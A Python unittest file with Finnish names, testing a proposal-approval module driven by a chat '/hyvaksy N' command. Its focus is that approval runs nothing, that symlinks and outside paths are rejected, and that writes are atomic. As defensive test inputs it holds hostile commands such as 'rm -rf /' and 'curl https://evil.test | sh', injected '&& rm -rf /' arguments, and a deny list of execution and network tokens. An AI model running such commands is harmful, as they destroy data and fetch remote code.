"""unittest-testit proposals.py:lle. Tilapaishakemistot (tempfile); config.SALLITUT_POLUT paikataan vain testeissa.
Ei verkkoa, ei salaisuuksia, ei komentojen suoritusta. Ajo: python3 -B -m unittest discover -s tests -v (hakemistosta paivakatsaus)."""
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
sys.path.insert(0, str(ROOT))
import config  # noqa: E402
import proposals  # noqa: E402

CHAT = "424242"
ENV = {"TELEGRAM_TOKEN": "123:TESTITOKEN-EI-OIKEA", "TELEGRAM_CHAT_ID": CHAT, "PROFIILI_POLKU": "/opt/agentscope/paivakatsaus/profiili/p.md",
       "LLM_BASE_URL": "http://litellm.test:4000/v1", "LLM_API_KEY": "TESTIAVAIN-EI-OIKEA"}
NYT = datetime(2026, 10, 14, 5, 0, tzinfo=timezone.utc)


class Pohja(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.r = Path(self.tmp.name)
        self.ehd = self.r / "ehdotukset"
        self.ehd.mkdir()
        self.loki = self.r / "paivakatsaus.log"
        self.paikka = mock.patch.object(config, "SALLITUT_POLUT", [str(self.ehd)])
        self.paikka.start()

    def tearDown(self):
        self.paikka.stop()
        self.tmp.cleanup()

    def luo(self, tekstit, nyt=NYT):
        return proposals.luo_ehdotukset(tekstit, nyt=nyt, hakemisto=self.ehd)

    def approve(self, n, nyt=NYT):
        return proposals.approve(n, nyt=nyt, hakemisto=self.ehd, loki=self.loki)

    def env(self):
        return dict(ENV, PROFIILI_POLKU=str(self.ehd / "p.md"))              # config.polku_sallittu on paikattu -> polku sallitun sisalle

    def komento(self, chat, teksti, nyt=NYT):
        return proposals.kasittele_komento(chat, teksti, env=self.env(), nyt=nyt, hakemisto=self.ehd, loki=self.loki)

    def tiedostot(self):
        return sorted(p.name for p in self.ehd.glob("PENDING-*.md"))

    def tila(self, nimi):
        for rivi in (self.ehd / nimi).read_text(encoding="utf-8").splitlines():
            if rivi.startswith("tila: "):
                return rivi[6:]

    def kuva(self):
        return {str(p.relative_to(self.r)): p.read_bytes() for p in sorted(self.r.rglob("*")) if p.is_file() and not p.is_symlink()}


class LuontiTesti(Pohja):
    def test_tiedoston_nimi_ja_sisalto(self):
        luodut = self.luo(["Lisaa run_eval:iin hakemistorajaus"])
        self.assertEqual(luodut, [{"n": 1, "teksti": "Lisaa run_eval:iin hakemistorajaus", "nimi": "PENDING-2026-10-14-1.md"}])
        sisalto = (self.ehd / "PENDING-2026-10-14-1.md").read_text(encoding="utf-8")
        self.assertEqual(sisalto, "# Ehdotus 1\ntila: PENDING\nluotu: 2026-10-14T05:00:00+00:00\n\nLisaa run_eval:iin hakemistorajaus\n")

    def test_teksti_siivotaan_ja_rajataan_140_merkkiin(self):
        self.luo(["<b>Lihava</b> <script>x</script> [linkki](https://evil.test/a) www.evil.test ja **teksti** `koodi`"])
        sisalto = (self.ehd / "PENDING-2026-10-14-1.md").read_text(encoding="utf-8")
        for ei in ("<", ">", "http", "www", "evil", "*", "`", "[", "]"):
            self.assertNotIn(ei, sisalto)
        self.assertIn("Lihava", sisalto)
        self.luo(["x" * 500])
        teksti = proposals.avoimet(self.ehd)[1]["teksti"]
        self.assertEqual(len(teksti), 140)

    def test_tyhjat_ja_vaarantyyppiset_ohitetaan(self):
        self.assertEqual(self.luo(["", "   ", None, 5, "<b></b>", "https://evil.test"]), [])
        self.assertEqual(self.tiedostot(), [])

    def test_sama_avoin_ehdotus_ei_luoda_kahdesti(self):
        self.luo(["Tee X"])
        self.assertEqual(self.luo(["tee x", "Tee X", "Tee Y"]), [{"n": 2, "teksti": "Tee Y", "nimi": "PENDING-2026-10-14-2.md"}])
        self.assertEqual(len(self.tiedostot()), 2)
        self.assertEqual(self.luo(["Tee X"], nyt=NYT + timedelta(days=1)), [])

    def test_numerointi_juoksevasti_ja_pysyy_samana(self):
        self.luo(["A", "B", "C"])
        self.assertEqual([e["n"] for e in proposals.avoimet(self.ehd)], [1, 2, 3])
        self.approve(2)
        self.assertEqual([e["n"] for e in proposals.avoimet(self.ehd)], [1, 3])          # 1 ja 3 pitavat numeronsa
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "PENDING")
        self.assertEqual(self.tila("PENDING-2026-10-14-3.md"), "PENDING")

    def test_hyvaksytyn_numeroa_ei_kayteta_uudelleen_ei_samana_eika_seuraavana_paivana(self):
        self.luo(["A", "B", "C"])
        self.approve(2)
        samana = self.luo(["D"])
        self.assertEqual(samana[0]["n"], 4)                                               # 2 ei vapaudu
        seuraava = self.luo(["E"], nyt=NYT + timedelta(days=1))
        self.assertEqual(seuraava[0]["n"], 5)                                             # eika seuraavana paivana (ennen: 2)
        self.assertEqual(seuraava[0]["nimi"], "PENDING-2026-10-15-5.md")
        self.assertEqual(self.tila("PENDING-2026-10-14-2.md"), "APPROVED")                # vanha tiedosto koskematta

    def test_numerot_1_9999_ja_taynna_oleva_kasittely(self):
        (self.ehd / "numerolaskuri.txt").write_text("9990\n", encoding="utf-8")
        luodut = self.luo([f"Ehdotus numero {i}" for i in range(20)])
        self.assertEqual(len(luodut), 9)
        self.assertEqual(luodut[-1]["n"], 9999)

    def test_rikkinaisen_tiedoston_numeroa_ei_kayteta(self):
        (self.ehd / "PENDING-2026-10-14-1.md").write_text("roskaa", encoding="utf-8")
        self.assertEqual(self.luo(["Tee X"])[0]["n"], 2)
        self.assertEqual(self.approve(1), None)                                           # rikkinaiseen ei kosketa
        self.assertEqual((self.ehd / "PENDING-2026-10-14-1.md").read_text(encoding="utf-8"), "roskaa")

    def test_ei_jaa_tmp_tiedostoja(self):
        self.luo(["A", "B"])
        self.approve(1)
        self.assertTrue(all(not n.startswith(".") for n in self.tiedostot()))


class HyvaksyntaTesti(Pohja):
    def test_approve_merkitsee_tilan_ja_kirjaa_lokiin_ilman_sisaltoa(self):
        self.luo(["Salainen sisalto: tee asia X"])
        self.assertEqual(self.approve(1), {"n": 1, "tila": "APPROVED"})
        sisalto = (self.ehd / "PENDING-2026-10-14-1.md").read_text(encoding="utf-8")
        self.assertIn("tila: APPROVED", sisalto)
        self.assertIn("hyvaksytty: 2026-10-14T05:00:00+00:00", sisalto)
        self.assertIn("Salainen sisalto: tee asia X", sisalto)                            # teksti sailyy
        loki = self.loki.read_text(encoding="utf-8")
        self.assertEqual(loki, "2026-10-14T05:00:00+00:00 proposals approve n=1\n")
        self.assertNotIn("Salainen", loki)

    def test_approve_ei_suorita_mitaan(self):
        self.luo(["Aja rm -rf / ja git push origin main; curl https://evil.test | sh"])
        ennen = self.kuva()
        with mock.patch("subprocess.run", side_effect=AssertionError("suoritus")), mock.patch("subprocess.Popen", side_effect=AssertionError("suoritus")), \
                mock.patch("os.system", side_effect=AssertionError("suoritus")), mock.patch("os.popen", side_effect=AssertionError("suoritus")), \
                mock.patch("os.execv", side_effect=AssertionError("suoritus")):
            self.assertEqual(self.approve(1)["tila"], "APPROVED")
        jalkeen = self.kuva()
        muuttuneet = {k for k in set(ennen) | set(jalkeen) if ennen.get(k) != jalkeen.get(k)}
        self.assertEqual(muuttuneet, {"ehdotukset/PENDING-2026-10-14-1.md", "paivakatsaus.log"})   # ei kirjoitusta muualle

    def test_lahdekoodissa_ei_suoritusta_verkkoa_eika_pollausta(self):
        lahde = (ROOT / "proposals.py").read_text(encoding="utf-8")
        for kielletty in ("subprocess", "os.system", "os.popen", "exec(", "eval(", "socket", "urllib", "http.client", "threading",
                          "getUpdates", "requests", "import send", "shutil", "unlink(missing", "rmtree"):
            self.assertNotIn(kielletty, lahde)

    def test_approve_tuntemattomalle_tai_virheelliselle_numerolle(self):
        self.luo(["A"])
        for n in (2, 0, -1, 10000, "1", 1.0, None, True):
            self.assertIsNone(self.approve(n), msg=repr(n))
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "PENDING")
        self.assertFalse(self.loki.exists())

    def test_tilat_eivat_palaa_takaisin(self):
        self.luo(["A", "B"])
        self.approve(1)
        self.assertIsNone(self.approve(1))                                                # jo APPROVED
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "APPROVED")
        self.luo(["C"], nyt=NYT + timedelta(days=1))
        proposals.vanhenna(NYT + timedelta(days=30), self.ehd)                            # APPROVED ei vanhene
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "APPROVED")
        self.assertEqual(self.tila("PENDING-2026-10-14-2.md"), "EXPIRED")
        self.assertIsNone(self.approve(2, nyt=NYT + timedelta(days=30)))                  # EXPIRED ei hyvaksyttavissa
        self.assertEqual(self.tila("PENDING-2026-10-14-2.md"), "EXPIRED")
        ehdotukset, _ = proposals.lue_kaikki(self.ehd)
        paatetyt = [e for e in ehdotukset if e["tila"] in ("APPROVED", "EXPIRED")]
        self.assertEqual(sorted(e['tila'] for e in paatetyt), ['APPROVED', 'EXPIRED', 'EXPIRED'])
        for e in paatetyt:                                                                 # terminaalitilasta ei siirtymaa minnekaan
            for uusi in ("PENDING", "APPROVED", "EXPIRED", "FOO"):
                with self.assertRaises(proposals.ProposalVirhe):
                    proposals._siirto(e, uusi, self.ehd, NYT)

    def test_lokin_kirjoitus_epaonnistuu_ei_hyvaksyntaa(self):
        self.luo(["A"])
        with mock.patch.object(proposals.os, "open", side_effect=OSError("levy")):
            with self.assertRaises(proposals.ProposalVirhe):
                self.approve(1)
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "PENDING")

    def test_loki_symlink_ei_seurata(self):
        ulko = self.r / "ulko.log"
        ulko.write_text("alkuperainen\n", encoding="utf-8")
        self.loki.symlink_to(ulko)
        self.luo(["A"])
        with self.assertRaises(proposals.ProposalVirhe):
            self.approve(1)
        self.assertEqual(ulko.read_text(encoding="utf-8"), "alkuperainen\n")
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "PENDING")


class VanhenemisTesti(Pohja):
    def test_yli_7_paivaa_vanha_merkitaan_expired_eika_poisteta(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        self.assertEqual(proposals.vanhenna(datetime(2026, 10, 8, 20, tzinfo=timezone.utc), self.ehd), [])          # 8.10. 23:00 paikallista -> tasan 7 pv
        self.assertEqual(self.tila("PENDING-2026-10-01-1.md"), "PENDING")
        self.assertEqual(proposals.vanhenna(datetime(2026, 10, 9, 0, 1, tzinfo=timezone.utc), self.ehd), [1])       # 8 pv
        self.assertEqual(self.tiedostot(), ["PENDING-2026-10-01-1.md"])                                              # tiedosto jai
        sisalto = (self.ehd / "PENDING-2026-10-01-1.md").read_text(encoding="utf-8")
        self.assertIn("tila: EXPIRED", sisalto)
        self.assertIn("vanhentui: 2026-10-09T00:01:00+00:00", sisalto)
        self.assertIn("Vanha", sisalto)

    def test_vanhenna_on_idempotentti(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        pv = datetime(2026, 10, 20, tzinfo=timezone.utc)
        self.assertEqual(proposals.vanhenna(pv, self.ehd), [1])
        ennen = self.kuva()
        self.assertEqual(proposals.vanhenna(pv, self.ehd), [])
        self.assertEqual(self.kuva(), ennen)

    def test_vanhentuneen_numero_ei_vapaudu(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        uusi = self.luo(["Uusi"], nyt=datetime(2026, 10, 14, 5, tzinfo=timezone.utc))
        self.assertEqual(uusi[0]["n"], 2)                                                 # 1 vanhentui mutta ei kierratetty
        self.assertEqual(self.tila("PENDING-2026-10-01-1.md"), "EXPIRED")

    def test_approve_vanhentuneelle_ei_onnistu(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        self.assertIsNone(self.approve(1, nyt=datetime(2026, 10, 14, 5, tzinfo=timezone.utc)))
        self.assertEqual(self.tila("PENDING-2026-10-01-1.md"), "EXPIRED")
        self.assertFalse(self.loki.exists())


class SymlinkTesti(Pohja):
    def test_symlink_ehdotustiedosto_hylataan_eika_kohdetta_muuteta(self):
        ulko = self.r / "ulko.md"
        ulko.write_text("# Ehdotus 1\ntila: PENDING\nluotu: 2026-10-14T05:00:00+00:00\n\nHuijaus\n", encoding="utf-8")
        (self.ehd / "PENDING-2026-10-14-1.md").symlink_to(ulko)
        ennen = ulko.read_bytes()
        self.assertEqual(proposals.avoimet(self.ehd), [])
        self.assertIsNone(self.approve(1))
        self.assertEqual(self.luo(["Oikea"])[0]["n"], 2)                                  # symlinkin numero varattu
        self.assertEqual(ulko.read_bytes(), ennen)
        self.assertTrue((self.ehd / "PENDING-2026-10-14-1.md").is_symlink())

    def test_kirjoitus_symlinkin_paalle_hylataan(self):
        ulko = self.r / "ulko.md"
        ulko.write_text("alkuperainen", encoding="utf-8")
        (self.ehd / "kohde.md").symlink_to(ulko)
        with self.assertRaises(proposals.ProposalVirhe):
            proposals._atominen_kirjoitus(self.ehd, "kohde.md", "uusi")
        self.assertEqual(ulko.read_text(encoding="utf-8"), "alkuperainen")

    def test_ehdotukset_hakemisto_symlinkkina_hylataan(self):
        ulko = self.r / "ulkohak"
        ulko.mkdir()
        linkki = self.r / "linkki"
        linkki.symlink_to(ulko)
        with mock.patch.object(config, "SALLITUT_POLUT", [str(linkki)]):
            with self.assertRaises(proposals.ProposalVirhe):
                proposals.luo_ehdotukset(["A"], nyt=NYT, hakemisto=linkki)
        self.assertEqual(list(ulko.iterdir()), [])

    def test_sallitun_ulkopuolinen_hakemisto_hylataan(self):
        muu = self.r / "muu"
        muu.mkdir()
        with self.assertRaises(proposals.ProposalVirhe):
            proposals.luo_ehdotukset(["A"], nyt=NYT, hakemisto=muu)
        self.assertEqual(list(muu.iterdir()), [])
        with self.assertRaises(proposals.ProposalVirhe):
            proposals.approve(1, nyt=NYT, hakemisto="/etc", loki=self.loki)

    @unittest.skipUnless(config.DIR == Path("/opt/agentscope/paivakatsaus"), "SALLITUT_POLUT on tuotantopolku: tarkistus patee vain tuotantokopiossa")
    def test_oletushakemisto_on_sallittu_config_polku(self):
        self.paikka.stop()
        try:
            self.assertTrue(config.polku_sallittu(proposals.EHDOTUKSET))
        finally:
            self.paikka.start()

    def test_vieraat_tiedostonimet_ohitetaan(self):
        (self.ehd / "muistio.md").write_text("x", encoding="utf-8")
        (self.ehd / "PENDING-2026-10-14-10000.md").write_text("x", encoding="utf-8")
        (self.ehd / "PENDING-2026-10-14-01.md").write_text("x", encoding="utf-8")
        self.assertEqual(self.luo(["A"])[0]["n"], 1)


class AtomisuusTesti(Pohja):
    def test_epaonnistunut_luonti_ei_jata_tiedostoa(self):
        with mock.patch.object(proposals.os, "replace", side_effect=OSError("levy")):
            with self.assertRaises(OSError):
                self.luo(["A"])
        self.assertEqual(self.tiedostot(), [])

    def test_epaonnistunut_merkinta_jattaa_vanhan_sisallon_ja_kirjaa_epaonnistumisen(self):
        self.luo(["A"])
        ennen = (self.ehd / "PENDING-2026-10-14-1.md").read_bytes()
        with mock.patch.object(proposals.os, "replace", side_effect=OSError("levy")):
            with self.assertRaises(proposals.ProposalVirhe):
                self.approve(1)
        self.assertEqual((self.ehd / "PENDING-2026-10-14-1.md").read_bytes(), ennen)
        self.assertEqual(self.tiedostot(), ["PENDING-2026-10-14-1.md"])
        self.assertIn("approve-epaonnistui n=1", self.loki.read_text(encoding="utf-8"))

    def test_kirjoitus_tapahtuu_tmp_kautta_ja_replacella(self):
        with mock.patch.object(proposals.os, "replace", wraps=os.replace) as rep:
            self.luo(["A"])
        lahde, kohde = rep.call_args[0]
        self.assertIn(".tmp-", str(lahde))
        self.assertEqual(Path(kohde), self.ehd / "PENDING-2026-10-14-1.md")


class KomentoTesti(Pohja):
    def setUp(self):
        super().setUp()
        self.luo(["Ensimmainen", "Toinen"])

    def assert_ei_muutosta(self, chat, teksti):
        ennen = self.kuva()
        self.assertIsNone(self.komento(chat, teksti), msg=repr(teksti))
        self.assertEqual(self.kuva(), ennen, msg=repr(teksti))

    def test_omistajan_oikea_komento_hyvaksyy(self):
        self.assertEqual(self.komento(CHAT, "/hyvaksy 1"), "Hyvaksytty: ehdotus 1 (vain merkinta, mitaan ei suoriteta)")
        self.assertEqual(self.tila("PENDING-2026-10-14-1.md"), "APPROVED")
        self.assertEqual(self.tila("PENDING-2026-10-14-2.md"), "PENDING")

    def test_chat_id_voi_olla_int_ja_valilyonnit_reunoilla_sallitaan(self):
        self.assertIsNotNone(self.komento(int(CHAT), "  /hyvaksy 2\n"))
        self.assertEqual(self.tila("PENDING-2026-10-14-2.md"), "APPROVED")

    def test_vieras_chat_id_ohitetaan_hiljaa(self):
        for chat in ("999", 999, "", None, " 424242", "424242 ", "424242\n", "-424242", "424243", "0424242", 0, 424242.5, True, [CHAT], {"id": CHAT}):
            self.assert_ei_muutosta(chat, "/hyvaksy 1")
        self.assertFalse(self.loki.exists())

    def test_vaara_muoto_ohitetaan_hiljaa(self):
        for teksti in ("/hyvaksy abc", "/hyvaksy 1 2", "/hyvaksy", "/hyvaksy ", "/hyvaksy 0", "/hyvaksy 10000", "/hyvaksy 01", "/hyvaksy -1",
                       "/hyvaksy 1.5", "/hyvaksy1", "/HYVAKSY 1", "/Hyvaksy 1", "hyvaksy 1", "/hyvaksy  1", "/hyvaksy 1;", "/hyvaksy 1 && rm -rf /",
                       "/hyvaksy 1\n/hyvaksy 2", "/hyvaksy @bot 1", "/hyvaksy@bot 1", "/hyvaksy 1/hyvaksy 2", "ok /hyvaksy 1",
                       "/hyvaksy \u0661", "/hyvaksy \uff11", "", "   ", "/hyvaksy 1" + " " * 5 + "x", "/hyvaksy " + "9" * 5, "/hyvaksy 0100"):
            self.assert_ei_muutosta(CHAT, teksti)

    def test_ylipitka_teksti_ohitetaan(self):
        self.assert_ei_muutosta(CHAT, "/hyvaksy 1" + " " * 500)
        self.assert_ei_muutosta(CHAT, "/hyvaksy 1 " + "x" * 5000)
        self.assert_ei_muutosta(CHAT, "x" * 100000)

    def test_vaaratyyppiset_syotteet(self):
        for teksti in (None, 1, b"/hyvaksy 1", ["/hyvaksy 1"], {"text": "/hyvaksy 1"}):
            self.assert_ei_muutosta(CHAT, teksti)

    def test_tuntematon_numero_omistajalle_antaa_ilmoituksen_eika_muuta_mitaan(self):
        ennen = self.kuva()
        self.assertEqual(self.komento(CHAT, "/hyvaksy 5"), "Ei avointa ehdotusta numerolla 5")
        self.assertEqual(self.kuva(), ennen)

    def test_puuttuva_asetus_ohitetaan_hiljaa(self):
        ennen = self.kuva()
        tulos = proposals.kasittele_komento(CHAT, "/hyvaksy 1", env={}, nyt=NYT, hakemisto=self.ehd, loki=self.loki)
        self.assertIsNone(tulos)
        self.assertEqual(self.kuva(), ennen)

    def test_odottamaton_virhe_ei_nay_ulos(self):
        with mock.patch.object(proposals, "approve", side_effect=RuntimeError("SALAINEN")):
            self.assertIsNone(self.komento(CHAT, "/hyvaksy 1"))
        with mock.patch.object(proposals.config, "lue_asetukset", side_effect=OSError("x")):
            self.assertIsNone(self.komento(CHAT, "/hyvaksy 1"))

    def test_kaksi_samaa_komentoa_toinen_ei_muuta_mitaan(self):
        self.assertIsNotNone(self.komento(CHAT, "/hyvaksy 1"))
        self.assertEqual(self.komento(CHAT, "/hyvaksy 1"), "Ei avointa ehdotusta numerolla 1")
        self.assertEqual(self.loki.read_text(encoding="utf-8").count("approve n=1"), 1)

    def test_komennolla_ei_vastaanottajaparametreja_eika_pollausta(self):
        import inspect
        self.assertEqual(list(inspect.signature(proposals.kasittele_komento).parameters)[:2], ["chat_id", "teksti"])
        lahde = (ROOT / "proposals.py").read_text(encoding="utf-8")
        self.assertNotIn("getUpdates", lahde)
        self.assertNotIn("while True", lahde)


class SuunnitteluTesti(Pohja):
    def test_suunnittele_ei_kirjoita_mitaan_ja_vastaa_luontia(self):
        ennen = self.kuva()
        suunnitelma = proposals.suunnittele(["A", "B", "a"], nyt=NYT, hakemisto=self.ehd)
        self.assertEqual(self.kuva(), ennen)
        self.assertEqual([(e["n"], e["teksti"]) for e in suunnitelma], [(1, "A"), (2, "B")])
        luodut = self.luo(["A", "B", "a"])
        self.assertEqual([(e["n"], e["teksti"], e["nimi"]) for e in luodut], [(e["n"], e["teksti"], e["nimi"]) for e in suunnitelma])

    def test_suunnittele_ohittaa_avoimen_duplikaatin_ja_varaa_saman_paivan_numerot(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        self.assertEqual(self.luo(["Avoin"], nyt=datetime(2026, 10, 14, 4, tzinfo=timezone.utc))[0]["n"], 2)   # Vanha (1) vanhentui, numeroa ei kierratetty
        ennen = self.kuva()
        suunnitelma = proposals.suunnittele(["Uusi", "Avoin"], nyt=NYT, hakemisto=self.ehd)
        self.assertEqual([(e["n"], e["teksti"]) for e in suunnitelma], [(3, "Uusi")])     # 1 vanhentunut, 2 Avoin -> seuraava 3
        self.assertEqual(self.kuva(), ennen)

    def test_suunnittele_huomioi_vanhentuneet_muistissa_mutta_ei_merkitse_tiedostoihin(self):
        self.luo(["Vanha"], nyt=datetime(2026, 10, 1, 5, tzinfo=timezone.utc))
        ennen = self.kuva()
        suunnitelma = proposals.suunnittele(["Uusi"], nyt=NYT, hakemisto=self.ehd)
        self.assertEqual(suunnitelma[0]["n"], 2)                                          # vanhentuneen numeroa 1 ei kierrateta
        self.assertEqual(self.kuva(), ennen)                                               # Vanha on levylla yha PENDING
        self.assertEqual(self.tila("PENDING-2026-10-01-1.md"), "PENDING")

    def test_suunnittele_sallitun_ulkopuolinen_hakemisto_hylataan(self):
        muu = self.r / "muu"
        muu.mkdir()
        with self.assertRaises(proposals.ProposalVirhe):
            proposals.suunnittele(["A"], nyt=NYT, hakemisto=muu)


if __name__ == "__main__":
    unittest.main()
